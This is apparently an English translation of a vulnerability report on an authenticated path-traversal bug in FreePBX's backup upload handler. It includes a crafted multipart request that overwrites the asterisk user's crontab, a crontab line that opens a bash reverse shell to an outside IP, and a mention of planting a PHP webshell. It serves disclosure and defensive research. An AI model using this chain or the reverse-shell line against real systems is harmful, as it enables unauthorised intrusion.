# FreePBX Admin Panel — Backup Upload Path Traversal RCE

> **Security Vulnerability Report** · English translation of the original report *freepbx后台rce.docx*

An attacker with administrator access can abuse the backup restore upload handler to traverse out of the upload directory and overwrite the `asterisk` user's crontab with a reverse-shell job — achieving remote code execution.

`Authenticated RCE` · `Path traversal → crontab overwrite` · `Affects v15 / v16 / v17`

## Key facts

| Field | Value |
| --- | --- |
| **Product** | FreePBX — Asterisk-based enterprise IPPBX |
| **Affected versions** | 15, 16, 17 and the latest GitHub code |
| **Privileges required** | Administrator account and password |
| **Attack vector** | Backup upload path traversal |
| **Impact** | RCE via crontab overwrite as `asterisk` |

## Contents

- [Overview](#overview)
- [Vulnerability Description](#vulnerability-description)
- [Affected Versions](#affected-versions)
- [Preconditions](#preconditions)
- [Technical Analysis](#technical-analysis)

---

## Overview

FreePBX is an enterprise-grade communications solution built on the Asterisk softswitch platform. It provides a rich set of IPPBX features, including SIP and PSTN connectivity, extensions, queues, call recording, ring groups, and more. FreePBX is widely popular for its flexibility and customisability, and it lets users deploy and manage complex communications systems without a high technical barrier. The product also ships a large catalogue of commercial modules that address the specific requirements of enterprise customers.

This report describes an authenticated remote code execution vulnerability in the FreePBX administration panel. The backup restore upload handler builds a filesystem destination from user-controlled chunk-upload parameters without filtering `../`, allowing an authenticated administrator to overwrite arbitrary files. Overwriting the `asterisk` user's crontab yields command execution, and the same primitive can be used to write a webshell.

## Vulnerability Description

### Unvalidated destination path

`admin/modules/backup/Backup.class.php — case 'uploadrestore'`

When moving the uploaded temporary file with `move_uploaded_file()`, the handler does not filter `../` in the destination path. An attacker can therefore overwrite scheduled tasks and obtain remote code execution, or write a webshell.

### Attacker-controlled path components

`$partialPath . $filename . $num`

The destination is assembled from the `dzuuid`, uploaded filename and `dzchunkindex` request parameters. All three components are user-controlled and are concatenated into the path without sanitisation.

The exploit chain:

1. **Upload** — a chunked request reaches the backup restore handler.
2. **Traverse** — the `dzuuid` value uses `../` to escape the uploads folder.
3. **Overwrite** — the filename plus chunk index rewrite the `asterisk` crontab.
4. **Execute** — cron fires the reverse shell as `asterisk`.

## Affected Versions

All versions. At the time of writing, the latest code published on GitHub is still vulnerable.

Testing confirmed that versions 15, 16, and 17 are all affected.

![Backup.class.php release/17.0 on GitHub](images/backup-upload/01.png)

*Figure 1. Latest code on GitHub (`FreePBX/backup`, branch `release/17.0`): `move_uploaded_file()` at line 445 still builds the destination from `$partialPath.$filename.$num` without filtering `../`.*

## Preconditions

A valid administrator account and password are required.

> **Note:** the backup restore handler is part of the authenticated admin interface. The chain is therefore an *authenticated* remote code execution vulnerability; no unauthenticated path was identified.

## Technical Analysis

The vulnerable handler and the exploit chain are analysed below, following the order of the original report.

### The vulnerable endpoint — `admin/modules/backup/Backup.class.php`

Execution reaches the vulnerable code when the case is `uploadrestore`:

![case uploadrestore in Backup.class.php](images/backup-upload/02.png)

*Figure 2. `Backup.class.php` — `ajaxHandler()`, `case 'uploadrestore'`.*

From line 374 onwards, the handler starts reading HTTP request parameters. `$uuid = $_POST['dzuuid']` is concatenated into the upload path without any `../` filtering.

![partialPath built from uuid](images/backup-upload/03.png)

*Figure 3. `$partialPath` is built from `$spooldir` and the user-supplied `$uuid` — no traversal filtering.*

```php
$tmp_name   = $_FILES['file']['tmp_name'];
$filename   = $_FILES['file']['name'];
$num        = $_POST['dzchunkindex'];
$num_chunks = $_POST['dztotalchunkcount'];
$uuid       = $_POST['dzuuid'];

$partialPath = sprintf('%s/backup/uploads/%s/', $spooldir, $uuid);
$target_file = $partialPath.$filename;

@mkdir($partialPath, 0755, true);
move_uploaded_file($tmp_name, $partialPath.$filename.$num);
```

`mkdir()` creates the concatenated `$partialPath` directory, but if the directory already exists it is neither created nor overwritten.

![mkdir call on partialPath](images/backup-upload/04.png)

*Figure 4. `@mkdir($partialPath, 0755, true)` — the traversed directory is created when missing.*

The value of `$num` is supplied through `$_POST['dzchunkindex']`.

`move_uploaded_file()` moves the uploaded temporary file to `$partialPath.$filename.$num` — that is, the partial path plus the uploaded filename plus `$_POST['dzchunkindex']`.

![move_uploaded_file with filename and num](images/backup-upload/05.png)

*Figure 5. The sink: `move_uploaded_file($tmp_name, $partialPath.$filename.$num)`.*

### Path traversal via `dzuuid`

By default, backup uploads are stored in:

```text
/var/spool/asterisk/backup/uploads
```

![Default uploads directory](images/backup-upload/06.png)

*Figure 6. The default upload directory on the server, `/var/spool/asterisk/backup/uploads`.*

As noted earlier, `$partialPath = sprintf('%s/backup/uploads/%s/', $spooldir, $uuid)`. Because `$uuid` — the value of `$_POST['dzuuid']` — is placed directly into the path, its value can be constructed to traverse directories.

![Request with dzuuid traversal](images/backup-upload/07.png)

*Figure 7. A request carrying `dzuuid=../../../../cron/crontabs`. The error response echoes the concatenated filesystem path, confirming that the traversal characters reach the path unfiltered.*

The traversal can be aimed at `/var/spool/cron/crontabs`, the directory that stores per-user cron jobs.

![Listing of /var/spool/cron/crontabs](images/backup-upload/08.png)

*Figure 8. `/var/spool/cron/crontabs` holds the per-user crontabs, including the `asterisk` user's.*

### Crafting the cron payload

The final filename is formed by concatenating the uploaded `$filename` and `$num`, so the request can be crafted to produce any desired name.

In the constructed packet below, `filename` is set to `asteris` and `dzchunkindex` to `k`, so that the concatenated filename becomes `asterisk`.

![Crafted packet with filename asteris and chunk index k](images/backup-upload/09.png)

*Figure 9. The crafted packet: `filename="asteris"` plus `dzchunkindex=k` produce the target name `asterisk`.*

```http
Content-Disposition: form-data; name="file"; filename="asteris"
Content-Type: text/plain

*/1 * * * * /bin/date +"\%Y-\%m-\%d-\%H:\%M:\%S - Cron OK" >> /tmp/cron_verify222aaaxaa123.log 2>&1
------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="dzchunkindex"

k
------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="dztotalchunkcount"

1
------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="dzuuid"

../../../cron/crontabs
------WebKitFormBoundary7MA4YWxkTrZu0gW--
```

Finally, the handler executes:

```php
move_uploaded_file($tmp_name, $partialPath.$filename.$num);
```

![filename and num concatenation highlighted](images/backup-upload/10.png)

*Figure 10. The destination name is the direct concatenation of `$filename` and `$num`, with no extension or name validation.*

When the file is moved, the value of `$partialPath.$filename.$num` resolves to:

```text
/var/spool/asterisk/backup/uploads/../../../cron/crontabs/asterisk
→ /var/spool/cron/crontabs/asterisk
```

Three levels of `../` climb from `uploads` back to `/var/spool`, then into `cron/crontabs`. The uploaded content therefore replaces the `asterisk` user's crontab.

### Sending the request

`move_uploaded_file()` can thus overwrite the `asterisk` user's scheduled tasks. A normal request tool such as Yakit cannot build a usable packet, however: the last line of a crontab must end with a `0x0a` newline, and those tools break the newline, so the cron job does not take effect. The packet must be sent with a Python script.

![Python script sending the request](images/backup-upload/11.png)

*Figure 11. Sending the crafted packet from a Python script. The 500 response is raised by the chunk-verification code after `move_uploaded_file()` has already written the file.*

After the request is sent, the `asterisk` user's crontab is successfully overwritten:

```cron
# /var/spool/cron/crontabs/asterisk
*/1 * * * * bash -c "bash -i >& /dev/tcp/111.228.54.7/9999 0>&1"
```

![cat asterisk crontab](images/backup-upload/12.png)

*Figure 12. `cat asterisk` — the overwritten crontab now runs a reverse-shell job every minute.*

A reverse shell to the attacker's VPS succeeds:

![Reverse shell listener](images/backup-upload/13.png)

*Figure 13. The VPS listener receives the reverse shell. Commands run as the `asterisk` user; `ip addr show` confirms the session.*

### Writing a webshell

The same access can also be used to write a webshell. A PHP webshell placed in the web root executes with the web server's privileges.

![PHP webshell returning phpinfo](images/backup-upload/14.png)

*Figure 14. A PHP webshell at `/1.php` returns a `phpinfo()` page (PHP 8.2.29), confirming code execution through the web root.*

---

> Exploit details are provided for authorised security testing and defensive research.
>
> English translation of the original report *freepbx后台rce.docx*.
